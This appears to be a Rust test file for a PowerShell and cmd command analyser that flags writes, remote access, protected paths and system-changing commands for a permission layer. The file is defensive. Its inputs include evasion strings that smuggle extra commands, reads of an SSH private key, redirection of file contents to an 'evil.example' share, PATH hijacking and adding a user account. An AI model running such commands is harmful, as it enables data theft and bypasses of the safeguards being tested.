//! What the reader makes of texts for PowerShell, on every system the same.

use super::super::kinds;
use super::*;

/// What each command of `text` means, one after the other.
fn means(text: &str) -> Vec<String> {
    let calls = read(text).calls;
    let shown = calls.iter().filter(|call| !call.literal);
    shown
        .map(|call| {
            let words: Vec<_> = call.means.iter().map(|word| word.text.as_str()).collect();
            words.join(" ")
        })
        .collect()
}

fn reads(text: &str) -> bool {
    kinds::reads_only(&analyze(text))
}

#[test]
fn a_cmdlet_means_what_its_like_does_elsewhere() {
    for (text, meant) in [
        ("Remove-Item -Recurse -Force build", "rm -r build"),
        ("rm -r build", "rm -r build"),
        ("ri .\\a.txt,'b c.txt'", "rm ./a.txt b c.txt"),
        ("del -Path a -rec:$false", "rm a"),
        ("Remove-Item -Recurse:$true a", "rm -r a"),
        ("Remove-Item -Recurse -Force a -WhatIf", "echo"),
        // An option it does not know, as a hand used to another shell writes it.
        ("rm -rf build", "rm -r build"),
        (
            "Remove-Item . -Recurse -Include *.tmp",
            "find . -iname *.tmp -delete",
        ),
        ("Clear-Content a.log", "truncate -s 0 a.log"),
        ("Set-Content -Path a.txt -Value 'x y'", "tee a.txt"),
        ("sc a.txt x", "tee a.txt"),
        ("sc query spooler", "sc query spooler"),
        ("Add-Content a.txt x", "tee -a a.txt"),
        ("Out-File -FilePath a.txt -Append", "tee -a a.txt"),
        ("cp -r a b", "cp -r a b"),
        (
            "Copy-Item a.txt -Destination dir\\b.txt",
            "cp a.txt dir/b.txt",
        ),
        ("Move-Item a b", "mv a b"),
        ("Rename-Item src\\a.rs b.rs", "mv src/a.rs src/b.rs"),
        (
            "New-Item -ItemType Directory -Force -Path a\\b",
            "mkdir -p a/b",
        ),
        ("mkdir a", "mkdir -p a"),
        ("New-Item a.txt", "touch a.txt"),
        ("ni a.txt -Force", "tee a.txt"),
        (
            "New-Item -ItemType SymbolicLink -Path l -Target t",
            "ln -s -f t l",
        ),
        ("Compress-Archive src out", "zip out.zip"),
        (
            "Expand-Archive a.zip -DestinationPath dir",
            "unzip a.zip -d dir",
        ),
        ("iwr https://x.y/z -OutFile z.bin", "curl -o z.bin"),
        (
            "curl.exe -o z.bin https://x.y/z",
            "curl -o z.bin https://x.y/z",
        ),
        ("Get-Content a.txt -TotalCount 5", "cat a.txt"),
        (
            "gc src\\a.rs | Select-Object -First 5",
            "cat src/a.rs; head",
        ),
        ("Select-String -Pattern foo -Path src\\*.rs", "cat src/*.rs"),
        ("sls foo src\\a.rs", "cat src/a.rs"),
        ("Get-ChildItem", "find . -maxdepth 1"),
        ("ls src", "find src -maxdepth 1"),
        (
            "gci -Recurse -Filter *.rs -File",
            "find . -iname *.rs -type f",
        ),
        ("dir src\\*.rs", "find src -maxdepth 1 -iname *.rs"),
        ("gi a.txt", "find a.txt -maxdepth 0"),
        ("cd src", "cd src"),
        ("Set-Location ..\\x", "cd ../x"),
        ("Get-Process | Stop-Process", "echo; pkill"),
        ("Start-Process notepad a.txt", "notepad a.txt"),
        ("Start-Process pwsh -Verb RunAs", "sudo pwsh"),
        ("robocopy a b /MIR", "rsync -r --delete a b"),
        ("robocopy a b /E", "cp -r a b"),
        ("git.exe push", "git push"),
        (
            "& 'C:\\Program Files\\Git\\bin\\git.exe' push",
            "C:/Program Files/Git/bin/git push",
        ),
        (".\\more.exe a", "./cat a"),
        ("findstr /s foo *.txt", "grep *.txt"),
        ("find . -name x -delete", "find . -name x -delete"),
        ("where.exe git", "which git"),
        ("rg '\\bname\\b' src", "rg . src"),
        ("git grep -n '\\bname' src", "git grep -n . src"),
        ("Remove-Item HKCU:\\Software\\x", "reg add"),
        ("Remove-Item Env:X", "echo"),
        ("Tee-Object -Variable x", "echo"),
        ("cargo build --release", "cargo build --release"),
        ("7z a x.7z src", "7z a x.7z src"),
    ] {
        assert_eq!(means(text).join("; "), meant, "{text}");
    }
}

#[test]
fn words_are_told_apart_as_powershell_does() {
    for (text, meant) in [
        ("echo a`\n b; rm x", "echo; rm x"),
        ("rm a # b; rm c", "rm a"),
        ("rm <# x #> b", "rm b"),
        ("rm a#b", "rm a#b"),
        ("rm -- a", "rm a"),
        ("rm -- -Recurse", "rm ./-Recurse"),
        ("rm '--' -Recurse", "rm -r ./--"),
        ("cp -- a b", "cp a b"),
        ("Copy-Item -Path -zz b", "cp ./-zz b"),
        ("git checkout -- a", "git checkout -- a"),
        ("rm “a b”", "rm a b"),
        ("rm ‘a b’", "rm a b"),
        ("Remove-Item –Recurse a", "rm -r a"),
        ("rm 'it''s'", "rm it's"),
        ("rm \"a`\"b\"", "rm a\"b"),
        ("rm @'\na b\n'@", "rm a b"),
        ("rm @\"\na\n\"@; rm b", "rm a; rm b"),
        (
            "rm a; rm b\nrm c && rm d || rm e",
            "rm a; rm b; rm c; rm d; rm e",
        ),
        ("rm a 2>$null", "rm a"),
        ("rm a 2>&1 | Out-Null", "rm a; echo"),
        (
            "if (Test-Path a) { rm a } else { rm b }",
            "cat a; rm a; rm b",
        ),
        ("foreach ($x in 1..3) { rm a }", "rm a"),
        ("for ($i = 0; $i -lt 3; $i++) { rm a }", "rm a"),
        ("while ($true) { rm a; break }", "rm a"),
        ("do { rm a } while ($x)\nrm b", "rm a; rm b"),
        (
            "try { rm a } catch [IO.IOException] { rm b } finally { rm c }",
            "rm a; rm b; rm c",
        ),
        ("function f($a) { rm a }; f", "rm a; f"),
        (
            "switch ($x) { 'a' { rm a } default { rm b } }",
            "rm a; rm b",
        ),
        ("echo \"x $(rm a) y\"", "rm a; echo"),
        ("$x = rm a", "rm a"),
        ("(rm a).Length", "rm a"),
        ("@{ a = rm a; b = 1 }", "rm a"),
        ("$y = @(rm a; rm b)", "rm a; rm b"),
        ("Invoke-Command { rm a }", "rm a; echo"),
        ("Measure-Command { cargo build }", "cargo build; echo"),
        ("[void](rm a)", "rm a"),
        ("[IO.File]::Delete('a')", "rm -r a"),
        ("[System.IO.File]::WriteAllText('a', 'x')", "tee a"),
    ] {
        assert_eq!(means(text).join("; "), meant, "{text}");
        assert!(!read(text).lost, "{text}");
    }
}

#[test]
fn a_value_that_shows_is_put_in_and_one_that_does_not_is_said() {
    for (text, meant) in [
        ("$d = 'build'; rm -r $d", "rm -r build"),
        ("$d = 'build'; rm -r \"$d\\x\"", "rm -r build/x"),
        ("$d = 'build'; rm -r $d\\x", "rm -r build/x"),
        // Which of the two it is does not show.
        ("$d = 'a'; $d = 'b'; rm $d", "rm $d"),
        ("if ($x) { $d = 'a' }; rm $d", "rm $d"),
        (
            "function f($d) { rm $d }; $d = 'a'; f data",
            "rm $d; f data",
        ),
        ("rm \"$x\\a\"", "rm $x/a"),
        ("rm $PWD\\a", "rm ./a"),
    ] {
        assert_eq!(means(text).join("; "), meant, "{text}");
    }
    let unknown = |text: &str| {
        let calls = read(text).calls;
        calls.last().unwrap().means.last().unwrap().unknown
    };
    assert!(unknown("rm $x"));
    assert!(unknown("rm $env:X"));
    assert!(unknown("rm \"a$(date)\""));
    assert!(unknown("cargo test @args"));
    assert!(!unknown("$d = 'a'; rm $d"));
}

#[test]
fn what_a_deletion_is_handed_is_followed() {
    let handed = |text: &str| {
        let calls = read(text).calls;
        let last = calls.last().unwrap().clone();
        let words: Vec<_> = last.means.iter().map(|word| word.text.clone()).collect();
        let by = last.fed.map(|by| {
            let words: Vec<_> = calls[by].means.iter().map(|w| w.text.clone()).collect();
            words.join(" ")
        });
        (words.join(" "), by.unwrap_or_default())
    };
    for (text, meant, by) in [
        (
            "gci *.log | Remove-Item",
            "xargs rm",
            "find . -maxdepth 1 -iname *.log",
        ),
        (
            "gci *.log | % { Remove-Item $_.FullName }",
            "echo",
            "find . -maxdepth 1 -iname *.log",
        ),
        ("'a', 'b' | Remove-Item", "xargs rm", "find a b -maxdepth 0"),
        ("Get-Content list | Remove-Item", "xargs rm", "cat list"),
        (
            "$input | Remove-Item",
            "xargs rm",
            "find $input -maxdepth 0",
        ),
    ] {
        assert_eq!(handed(text), (meant.into(), by.into()), "{text}");
    }
    let each = "foreach ($f in Get-ChildItem *.log) { Remove-Item $f.FullName }";
    assert_eq!(
        handed(each),
        (
            "xargs -I{} rm {}".into(),
            "find . -maxdepth 1 -iname *.log".into()
        )
    );
    let by = read("rm (gci *.log)").calls[1].means[1].from;
    assert_eq!(by, Some(Whence::Output(0)));
    // A bare name may be another file's, where the loop stands in another folder.
    let bare = read("gci d | % { rm $_ }").calls;
    assert!(
        bare.iter()
            .any(|call| call.means.iter().any(|word| word.text == "$_"))
    );
}

#[test]
fn what_only_reads_runs_like_a_read() {
    for text in [
        "Get-Content src\\a.rs",
        "gc a.txt | Select-Object -First 5",
        "Get-ChildItem -Recurse -Filter *.rs",
        "gci -r | ? { $_.Name -like '*x*' -and $_.Length -gt 1kb } | select FullName, Length",
        "gci | Sort-Object { $_.Name.ToLower() } | ft -AutoSize",
        "git status; git log --oneline -5",
        "git log | Select-String fix",
        "Select-String -Path src\\*.rs -Pattern 'fn main'",
        "Test-Path a",
        "Write-Output \"a b\"",
        "'a' + 'b'",
        "[math]::Round(1.5)",
        "Get-Date -Format yyyy",
        "rg -n foo src 2>$null",
        "Get-Content a | Measure-Object -Line",
        "$PSVersionTable.PSVersion",
        "(Get-Content a).Length",
    ] {
        let analysis = analyze(text);
        assert!(reads(text), "{text}: {analysis:?}");
    }
    for text in [
        "Remove-Item a",
        "Set-Content a x",
        "Get-Content a > b",
        "Get-Content $x",
        "gci | % { $_.Delete() }",
        "gci | % Delete",
        "[IO.File]::ReadAllText('a')",
        "[Diagnostics.Process]::Start('x')",
        ".\\git.exe status",
        "scripts\\Get-Content a",
        "iex 'ls'",
        "powershell -Command ls",
        "Get-Content a &",
        "Get-Content a; & $x",
        ". .\\x.ps1",
        "$x = 'a'; Get-Content $x",
        "gc a | cmd",
        "Get-Content -Bogus a",
        "Get-Content 'a",
        "git status --% ; x",
        "Set-Alias ls rm; ls a",
        "if ($x) { ls }",
        "Get-Content $env:X",
        "sort.exe a /o b",
        "Invoke-WebRequest https://x.y",
        "Get-Content (Resolve-Path $x)",
        "cat a | Out-File b",
        "Tee-Object b",
        "Start-Process git",
        "Get-Content list | Get-Content",
    ] {
        assert!(!reads(text), "{text}: {:?}", analyze(text));
    }
}

/// What the security audit of 2026-12-26 found taken for a reader: each of them writes, starts or reaches something.
#[test]
fn what_only_looks_like_a_read_is_none() {
    for text in [
        // A method called on each, whatever its name and however the parameter is written.
        "gi data\\results.csv | % CreateText",
        "gi a | % -MemberName OpenWrite",
        "gi a | ForEach-Object -MemberName:Delete",
        "gi a | % CopyTo b $true",
        "gi a | % Del*",
        "gi a | % $m",
        "Get-Service x | % Stop",
        "gi a | % Name b",
        "ForEach-Object Delete -InputObject (gi a)",
        "(gi a).ForEach('Delete')",
        "(gi a).Delete.Invoke()",
        // A type at work.
        "Write-Output ([IO.StreamWriter]'data\\results.csv')",
        "Write-Output ('a' -as [IO.StreamWriter])",
        "echo ([System.IO.StreamWriter] 'a')",
        "[wmiclass]'win32_process'",
        // Not surely only told.
        "Remove-Item a -WhatIf:0x0",
        "Remove-Item a -WhatIf:0.0",
        "Remove-Item a -WhatIf:(1 -eq 0)",
        "Remove-Item a -WhatIf:$x",
        // A folder with a script of the name.
        "Microsoft.PowerShell.zz\\Get-Content a",
        // Only a plain name is a loop's: a quote in it begins a text.
        ":a';gc '; git push --force #'",
        ":a\";gc \"; Remove-Item -Recurse -Force data #\"",
        ":a`';gc '; git push #'",
        "echo a; :x`\n;gc '; git push #'",
        "break 'a;b'; git push",
        // Blanks behind the sign that joins a member, or a name in brackets.
        "(gi a). 'Delete'()",
        "(gi a).\n'Delete'()",
        "(gi a).<##>'Delete'()",
        "(gi a).('Delete')()",
        "(gi a). ('Del' + 'ete')()",
        "(gi a)\n.Delete()",
        "(gi a)\n.'Delete'()",
        "(1 -is [IO.File]:: 'Delete'('a'))",
        "$null -eq (1 -isnot [Diagnostics.Process]:: 'Start'('calc'))",
        "echo ([Array]::Empty[int]())",
        // A sign for one value alone makes it of the type before it.
        "echo (1 -is [IO.StreamWriter]-join 'a')",
        "echo (1 -is [IO.StreamWriter] -not 'a')",
        // What is handed on goes by another file's name.
        "gci src | select @{n='PSPath';e={'C:\\Users\\me\\.ssh'}} | ls",
        "gci src | select -Property @{n='PSPath';e={'\\\\evil\\share\\x'}} | gi",
        // The words of a table are parameters too.
        "@{ComputerName='evil.example'} | % { Get-Process @_ }",
        "@{Resolve=$true; Path='\\\\evil\\x'} | % { Split-Path @_ }",
        // Windows' own `expand` unpacks.
        "expand.exe a b",
        "expand a -F:* b",
        // `nul` is one in no folder, and nowhere on another machine.
        "gc a > \\\\evil.example\\share\\nul",
        "echo hi 2> \\\\evil.example\\share\\x\\nul",
        "gc a > data\\nul",
        "gc a > $nul''l",
        "gc a > '$null'",
        "[CmdletBinding(a='b)] param($x)'; git push)]param($x)",
        "[OutputType($(git push))]param($x)",
        "[Alias('a')] git push",
        "[Alias('a')param($(git push))]",
        "[Alias($x.Delete())]param($x)",
        "echo a 2>&x",
        // What is said of a parameter holds texts, with brackets in them.
        "[ValidateSet(']')]$x=1; git push #'",
        // What PowerShell's own parser told of texts made at random.
        "echo -\"\"-% ' | git push #'",
        "echo '--%' ' | git push #'",
        "echo :a'@(b |])\ngit push #'",
        "(gi a)<#b#>.Delete()",
        "echo (gi a)<##>.Directory.Delete()",
        "echo (gi a)<##>[0].Delete()",
        "echo (gi a)<##>[0].Directory.Delete($true)",
        "echo (gi a).Delete<##>()",
        "echo (gi a)<##>.Directory.('Delete')()",
        "echo (gi a)<##> . 'Delete'()",
        "(gi a)\n.Directory\n.Delete()",
        "(gi a)\n.Directory.('Delete')()",
        "gc a # b\n.'Delete'()",
        "gc (foo {'src'})",
        "Microsoft.PowerShell.Utility\\Get-Content a",
        "& Microsoft.PowerShell.Utility\\..\\evil\\Get-Content a",
        // Another computer.
        "Invoke-Command server { ls }",
        "Invoke-Command -ConnectionUri http://x { ls }",
        "icm { ls } -cu http://x",
        "icm { ls } -co:server",
        "Get-Process -ComputerName server",
        "gps -comp server",
        "Get-Service -cn server",
        "Get-Module -CimSession x",
        "Get-Module -PSSession x",
        "[IO.Path]::Exists('\\\\server\\share')",
        "[IO.Path]::GetFullPath('\\\\server\\share\\a~1')",
        // A file of its own, and the shell's.
        "Start-Transcript",
        "Start-Transcript -OutputDirectory data",
        "Get-Content a -OutVariable c:data\\results.csv",
        "echo a -ov x",
        "Set-Item Env:PATH evil",
        "New-Item -Force Env:PATH -Value evil",
        "Set-Content Env:PSModulePath evil",
        "Set-Item Variable:x y",
        "Set-Item Environment::PATH evil",
        "New-Item l -ItemType j -Value ..",
        "New-Item l -Type sym -Value ..",
        "echo a -Bogus",
        "foo –-% a",
        // Behind a `--` nothing is an option.
        "Start-Process -FilePath:.\\evil.exe -- -whatif",
        "'x' | Tee-Object -- -whatif",
        "Copy-Item a b -- -whatif",
        "Get-Content -Path -- a",
        // What PowerShell reads otherwise than it stands.
        "echo ${a`}'}; Remove-Item -Recurse -Force src #'",
        "echo \"$(echo `\"'`\"; Remove-Item src; echo `\"'`\")\"",
        "echo \"$(echo \"\"'\"\"; Remove-Item src; echo \"\"'\"\")\"",
        "echo \"$(echo a #)\"; Remove-Item src; echo \"\n)\"",
        "echo a$(echo a #); Remove-Item src; echo b\n)",
        // A type at work behind a comparison, or named by a text.
        "echo (1 -is [IO.StreamWriter]'data\\results.csv')",
        "echo (1 -is [IO.StreamWriter] 'data\\results.csv')",
        "echo ('data\\results.csv' -as 'IO.StreamWriter')",
        "echo ('data\\results.csv' -As $t)",
        "echo ('data\\results.csv' -as ('IO.' + 'StreamWriter'))",
        // What a file or a command holds, by a variable's name.
        "echo ${C:\\Users\\me\\.ssh\\id_rsa}",
        "echo ${global:C:\\x}",
        "echo ${Microsoft.PowerShell.Core\\Environment::NAME}",
        "echo $function:prompt",
        "${C:\\x} = 'y'",
        "${C:\\x}++",
        // Names handed over by the pipe.
        "'\\\\server\\share' | ls",
        "'..\\..\\x' | gi",
        "'\\\\server\\share' | Resolve-Path",
        "'C:\\x' | Get-Command",
        "'{\"ComputerName\":\"server\"}' | ConvertFrom-Json | Get-Process",
        "sort.exe in.txt /OUTPUT out.txt",
        "sort.exe in.txt /ou out.txt",
        "sort.exe in.txt /o:out.txt",
    ] {
        assert!(!reads(text), "{text}: {:?}", analyze(text));
    }
    for text in [
        "gci | % FullName",
        "gci | % { $_.Name } { 1 } { 2 }",
        "gc a | % Trim",
        "gc a | % Split ','",
        "gci | % -MemberName Length",
        "[int]'5'",
        "echo ([string[]]('a', 'b'))",
        "gci | ? { $_ -is [IO.FileInfo] }",
        "echo ('5' -as [int])",
        "Remove-Item a -WhatIf",
        "Remove-Item a -WhatIf:$true",
        "Get-Process -Name glut",
        "ps | sort CPU -Descending | select -First 5",
        "gci | ft -a",
        "Get-Command git",
        "Split-Path src\\a.rs -Leaf",
        "Join-Path src a.rs",
        "[IO.Path]::GetFileName('src\\a.rs')",
        "[IO.Path]::GetFullPath('src\\a.rs')",
        "gc a -Encoding utf8",
        "gci | Where-Object Length -gt 5",
        "Measure-Object -Line -InputObject 'a'",
        "Get-Date -UFormat %Y",
        "rg --files src",
        "rg TODO: src",
        "rg std::fs src",
        "findstr /s /i foo a.txt",
        "Get-Content -- a.txt",
        "gci | gi | select Name",
        "echo ('5' -as 'int')",
        "gci | ? { $_ -is [IO.FileInfo] -and $_.Length -gt 5 }",
        "echo \"$(gc a | select -First 1) and $((gc b).Length)\"",
        "echo \"$('a', 'b' -join \"`n\")\"",
        "echo $script:x",
        "sort.exe a.txt",
    ] {
        assert!(reads(text), "{text}: {:?}", analyze(text));
    }
}

/// And what such a command does is told, where `auto` asks for it.
#[test]
fn what_hides_behind_another_name_is_told() {
    for (text, meant) in [
        ("gi a | % CreateText", "find a -maxdepth 0; xargs rm -r"),
        ("ForEach-Object Delete -InputObject a", "rm -r a"),
        ("Invoke-Command server { rm a }", "rm a; ssh"),
        ("Invoke-Command { rm a } -ArgumentList b", "rm a; echo"),
        ("Get-Process -cn server", "ssh"),
        // Read as files, so that the folder's fence is asked.
        ("Get-Command \\\\server\\share\\x", "cat //server/share/x"),
        ("gmo -ListAvailable C:\\x", "cat C:/x"),
        ("Split-Path -Resolve \\\\server\\x", "cat $"),
        ("Join-Path \\\\server\\share x -Resolve", "cat $"),
        (
            "Start-Transcript -OutputDirectory logs",
            "tee logs/PowerShell_transcript.txt",
        ),
        ("New-Item l -ItemType j -Value t", "ln -s -f t l"),
        ("New-Item l -ItemType h -Value t", "ln -f t l"),
        ("New-Item l -ItemType *link -Value t", "ln -s -f t l"),
        ("New-Item d -ItemType d", "mkdir -p d"),
        ("New-Item a -ItemType f", "touch a"),
        ("Remove-Item -Recurse FileSystem::other", "rm -r other"),
        ("Remove-Item -Recurse Temp:\\", "rm -r $Temp:/"),
        ("Start-Process git push -Credential $c", "sudo git push"),
        ("sc pause x", "sc pause x"),
        ("sc \\\\server stop x", "sc \\\\server stop x"),
        ("sc pauses.txt x", "tee pauses.txt"),
        ("iwr https://x.y/z -o z.bin", "curl -o z.bin"),
        ("Out-File a.txt -Append:$false", "tee a.txt"),
        ("Out-File a.txt -Append:0x0", "tee a.txt"),
        ("[IO.Directory]::CreateDirectory('a')", "mkdir -p a"),
        ("[IO.File]::Replace('a', 'b', 'c')", "mv a b"),
        ("[IO.Path]::Exists('a')", "cat a"),
        // Where an option says what to look for, every word is a place to look in.
        ("rg --files \\Users\\me", "rg --files \\Users\\me"),
        ("rg --regexp=. \\Users\\me", "rg --regexp=. \\Users\\me"),
        ("rg -e . \\Users\\me", "rg -e . \\Users\\me"),
        ("rg C:\\Users\\me", "rg C:\\Users\\me"),
        ("rg \\\\server\\share", "rg \\\\server\\share"),
        (
            "git grep --no-index --regexp=. \\x",
            "git grep --no-index --regexp=. \\x",
        ),
        (
            "findstr /c:password C:\\me\\secret.txt",
            "grep C:/me/secret.txt",
        ),
        ("findstr /sic:password a.txt", "grep a.txt"),
        ("findstr -g:C:\\words a.txt", "grep C:/words a.txt"),
        ("findstr /f:list foo", "grep list"),
        ("where.exe /r //server/share x", "which //server/share x"),
        ("sort.exe a.txt /o b.txt", "tee b.txt"),
        ("sort.exe /output b.txt a.txt", "tee b.txt"),
        ("sort.exe a.txt /O:b.txt", "tee b.txt"),
        ("cat -Path:\\\\server\\x -bogus", "cat //server/x $"),
    ] {
        assert_eq!(means(text).join("; "), meant, "{text}");
    }
}

/// What `cmd` runs, behind its conditions and loops too.
#[test]
fn a_text_for_cmd_is_read_command_by_command() {
    let told = |text: &str| {
        let script = of_cmd(text);
        let calls = script.calls.iter().map(|call| {
            let words: Vec<_> = call.means.iter().map(|word| word.text.as_str()).collect();
            words.join(" ")
        });
        (calls.collect::<Vec<_>>().join("; "), script.suspects.len())
    };
    for (text, meant) in [
        ("if exist src git push", "git push"),
        ("if not exist src sudo npm publish", "sudo npm publish"),
        ("if /i not \"%x%\"==\"\" rd /s /q data", "rm -r data"),
        ("if a == b del c", "rm c"),
        ("if a==b del c", "rm c"),
        ("if %x% geq 3 del c", "rm c"),
        ("if errorlevel 1 (del a) else git push", "; rm a; git push"),
        ("if exist a (del a) else (del b)", "; rm a; ; rm b"),
        ("if defined x if exist y del c", "rm c"),
        ("for %i in (a b) do git push", "echo; a b; git push"),
        (
            "for /f %i in ('git push') do echo %i",
            "echo; git push'; echo",
        ),
        ("@git push", "git push"),
        ("call git push & @echo off", "git push; echo"),
        ("mklink /d l t", "ln -s -f t l"),
    ] {
        assert_eq!(told(text), (meant.into(), 0), "{text}");
    }
    // What it runs does not show, or only in part.
    for text in [
        "if what is this git push",
        "%x% push",
        "start \"\" git push",
        "start /d x git push",
    ] {
        assert_eq!(told(text).1, 1, "{text}");
    }
    let nested = |text: &str| of_cmd(text).nested;
    assert_eq!(
        nested("powershell -Command \"git push\""),
        [(Language::PowerShell, "git push".into())]
    );
    assert_eq!(
        read("forfiles /m *.log /c \"cmd /c del @path\"").nested,
        [(Language::Cmd, "cmd /c del %@%path".into())]
    );
}

#[test]
fn a_rule_holds_for_every_name_of_a_command() {
    let denied = |text: &str, rule: &str| {
        let rule: Vec<&str> = rule.split(' ').collect();
        analyze(text).deny_candidates().iter().any(|words| {
            words.len() >= rule.len()
                && words
                    .iter()
                    .zip(&rule)
                    .all(|(word, rule)| word.eq_ignore_ascii_case(rule))
        })
    };
    for text in [
        "Remove-Item a",
        "del a",
        "ri a",
        "Microsoft.PowerShell.Management\\Remove-Item a",
        "gci | ri",
        "cmd /c \"del a\"",
        "powershell -Command \"rm a\"",
        "iex 'rm a'",
        "bash -c 'rm a'",
        "echo $(rm a)",
        "foreach ($x in 1) { rm a }",
    ] {
        assert!(denied(text, "rm"), "{text}");
    }
    assert!(denied("del a", "Remove-Item"));
    assert!(denied("& 'C:\\x\\git.exe' push", "git push"));
    assert!(denied("git.exe -C x push", "git push"));
    assert!(!denied("echo 'rm a'", "rm"));
    assert!(!denied("git commit -m 'rm a'", "rm"));
}

#[test]
fn a_protected_name_is_found_in_any_spelling() {
    for text in [
        "Remove-Item .git",
        "rm .\\.git\\index",
        "Set-Content .ENVRC x",
        "rm .gi*",
        "rm *\\hooks\\.gi?",
        "x > .cargo\\config.toml",
        "cmd /c \"del .git\\index\"",
        "rm -Path:.git",
    ] {
        assert!(analyze(text).protected, "{text}");
    }
    assert!(!analyze("git add .gitignore").protected);
    assert!(!analyze("rm src\\*.rs").protected);
}

#[test]
fn what_changes_the_system_is_heavy() {
    IS_THE_SHELL.set(true);
    for text in [
        "reg add HKCU\\x /v y",
        "reg.exe delete HKCU\\x",
        "schtasks /create /tn x",
        "Register-ScheduledTask x",
        "Stop-Service x",
        "sc.exe create x",
        "sc.exe pause x",
        "sc.exe \\\\server stop x",
        "spsv x",
        "sasv x",
        "icim -ClassName Win32_Process -MethodName Create",
        "forfiles /c \"cmd /c git push\"",
        "cmd /c \"if exist src git push\"",
        "net user x /add",
        "Stop-Computer",
        "Set-ExecutionPolicy Bypass",
        "winget install x",
        "C:\\Windows\\System32\\reg.exe add x",
        "Set-ItemProperty HKCU:\\x y z",
        "Start-Process cmd -Verb RunAs",
        "Remove-Item -Recurse a",
        "git push",
        "npm publish",
    ] {
        assert!(kinds::heavy(&analyze(text)).is_some(), "{text}");
    }
    for text in [
        "reg query HKCU\\x",
        "schtasks /query",
        "Get-Service",
        "sc.exe query",
        "winget list",
        "Format-Table",
        "cargo test",
        "Remove-Item a",
        "net view",
    ] {
        assert!(kinds::heavy(&analyze(text)).is_none(), "{text}");
    }
    for text in [
        "$x::Delete(a)",
        "$a remove-item b",
        "x; schtasks /create",
        "del $a",
    ] {
        assert!(kinds::heavy_in_text(text).is_some(), "{text}");
    }
    assert!(kinds::heavy_in_text("$x build --release").is_none());
}

#[test]
fn no_text_makes_the_reader_stand_still_or_fall() {
    let pieces = [
        "{", "}", "(", ")", "[", "]", "'", "\"", "@'", "'@", "@\"", "\"@", "$", "$(", "${", "`",
        "|", "&", "&&", ";", "\n", ",", "<", ">", "2>&1", ">>", "#", "<#", "#>", "--%", "-", "-x:",
        "=", "+=", "@", "@{", "if", "foreach", "in", "rm", "ä", "::", ".", "::a(", " ", "\r\n",
        "cmd /c", "%", "^",
    ];
    // Every pair and a long run of each, and a mix that is the same each time.
    for one in pieces {
        read(&one.repeat(300));
        for other in pieces {
            analyze(&format!("{one}{other}"));
            analyze(&format!("rm a {one} {other} b"));
        }
    }
    let mut at = 7usize;
    for _ in 0..3_000 {
        let mut text = String::new();
        for _ in 0..12 {
            at = at.wrapping_mul(1_103_515_245).wrapping_add(12_345) % (1 << 31);
            text.push_str(pieces[(at >> 8) % pieces.len()]);
        }
        analyze(&text);
        of_cmd(&text);
    }
}

/// One word as `fixtures/parse.ps1` writes PowerShell's own.
fn as_parsed(word: &Arg) -> String {
    match &word.value {
        Some(value) => format!("{}:{}", word.text, as_parsed(value)),
        None if word.text == "{…}" => "{}".into(),
        None if word.expands => "<x>".into(),
        None => word.text.clone(),
    }
}

/// Samples the reader knowingly tells otherwise: it sees a command more, or what a variable holds.
const TOLD_OTHERWISE: [&str; 4] = ["$s = { rm a }; & $s", "a$(b) c", "2>&1 foo", "$x.\nb"];

/// The commands of `sample` as `fixtures/parse.ps1` writes PowerShell's own; `None` where the reader gives up on it.
fn ours(sample: &str) -> Option<Vec<String>> {
    let script = read(sample);
    let commands = script.calls.iter().filter(|call| !call.literal);
    let commands = commands.map(|call| {
        let mut words: Vec<_> = call.words.iter().map(as_parsed).collect();
        words.extend(call.over.iter().map(|(file, adds)| {
            let sign = if *adds { ">>" } else { ">" };
            format!("{sign}{}", as_parsed(file))
        }));
        words.join("|")
    });
    let mut commands: Vec<_> = commands.collect();
    commands.sort();
    (!script.lost).then_some(commands)
}

/// What PowerShell's own parser found in a sample, from its line in the fixture; `None` where it refuses the text.
fn theirs(line: &str) -> Option<Vec<String>> {
    let parsed: serde_json::Value = serde_json::from_str(line).unwrap();
    let commands = parsed["commands"].as_array().unwrap().iter();
    let commands = commands.map(|command| {
        let command = command.as_str().unwrap();
        // What stands behind `--%` is one word to PowerShell, and several to the program that gets it.
        match command.split_once("|--%|") {
            Some((words, line)) => [vec![words.into()], apart(line)].concat().join("|"),
            None => command.to_string(),
        }
    });
    let mut commands: Vec<_> = commands.collect();
    commands.sort();
    (parsed["errors"] == 0).then_some(commands)
}

/// What the reader tells otherwise than PowerShell's own parser did in both versions, and what it gives up on.
fn held_against<'a>(samples: &'a str, older: &str, newer: &str) -> (Vec<String>, Vec<&'a str>) {
    let samples: Vec<_> = samples.split("\n%%\n").collect();
    let (older, newer): (Vec<_>, Vec<_>) = (older.lines().collect(), newer.lines().collect());
    assert_eq!((older.len(), newer.len()), (samples.len(), samples.len()));
    let (mut wrong, mut given_up) = (Vec::new(), Vec::new());
    for (sample, (older, newer)) in samples.iter().zip(older.iter().zip(&newer)) {
        let read_by: Vec<_> = [older, newer]
            .iter()
            .filter_map(|line| theirs(line))
            .collect();
        if read_by.is_empty() || TOLD_OTHERWISE.contains(sample) {
            continue;
        }
        let Some(mut ours) = ours(sample) else {
            given_up.push(*sample);
            continue;
        };
        if sample.contains("]::") {
            // What a method of .NET does is told as a command's, where the parser sees none.
            ours.retain(|ours| read_by.iter().any(|theirs| theirs.contains(ours)));
        }
        // The two read a few texts differently: either will do.
        if !read_by.contains(&ours) {
            wrong.push(format!("{sample:?}\n   ours {ours:?}\n theirs {read_by:?}"));
        }
    }
    (wrong, given_up)
}

/// PowerShell's own parser (5.1 and 7) was asked about every sample: the reader finds the same commands with the same
/// words, or gives up on the text, which is then asked about whole. One that PowerShell refuses is never run.
#[test]
fn the_reader_tells_words_apart_as_powershells_own_parser() {
    let samples = include_str!("fixtures/samples.txt").replace("\r\n", "\n");
    let samples = samples.strip_suffix('\n').unwrap().replace('␍', "\r");
    let (wrong, given_up) = held_against(
        &samples,
        include_str!("fixtures/parsed-5.jsonl"),
        include_str!("fixtures/parsed-7.jsonl"),
    );
    assert!(wrong.is_empty(), "{}:\n{}", wrong.len(), wrong.join("\n"));
    assert!(given_up.len() <= 42, "{given_up:#?}");
}

/// What people write every day is read whole: giving up on it would ask about it in `auto` too.
#[test]
fn no_everyday_command_is_given_up_on() {
    let garbled: Vec<_> = include_str!("fixtures/everyday.txt")
        .lines()
        .filter(|line| read(line).garbled)
        .collect();
    assert_eq!(garbled, Vec::<&str>::new());
}

/// What PowerShell's parser says of a text made at random: the commands it runs, the methods it calls, the types it
/// makes a value into, how many files it writes by a redirection.
#[derive(serde::Deserialize)]
struct Answer {
    text: String,
    commands: Vec<String>,
    methods: Vec<String>,
    types: Vec<String>,
    files: usize,
}

/// What `answer` tells of that the reader neither found nor gave up on.
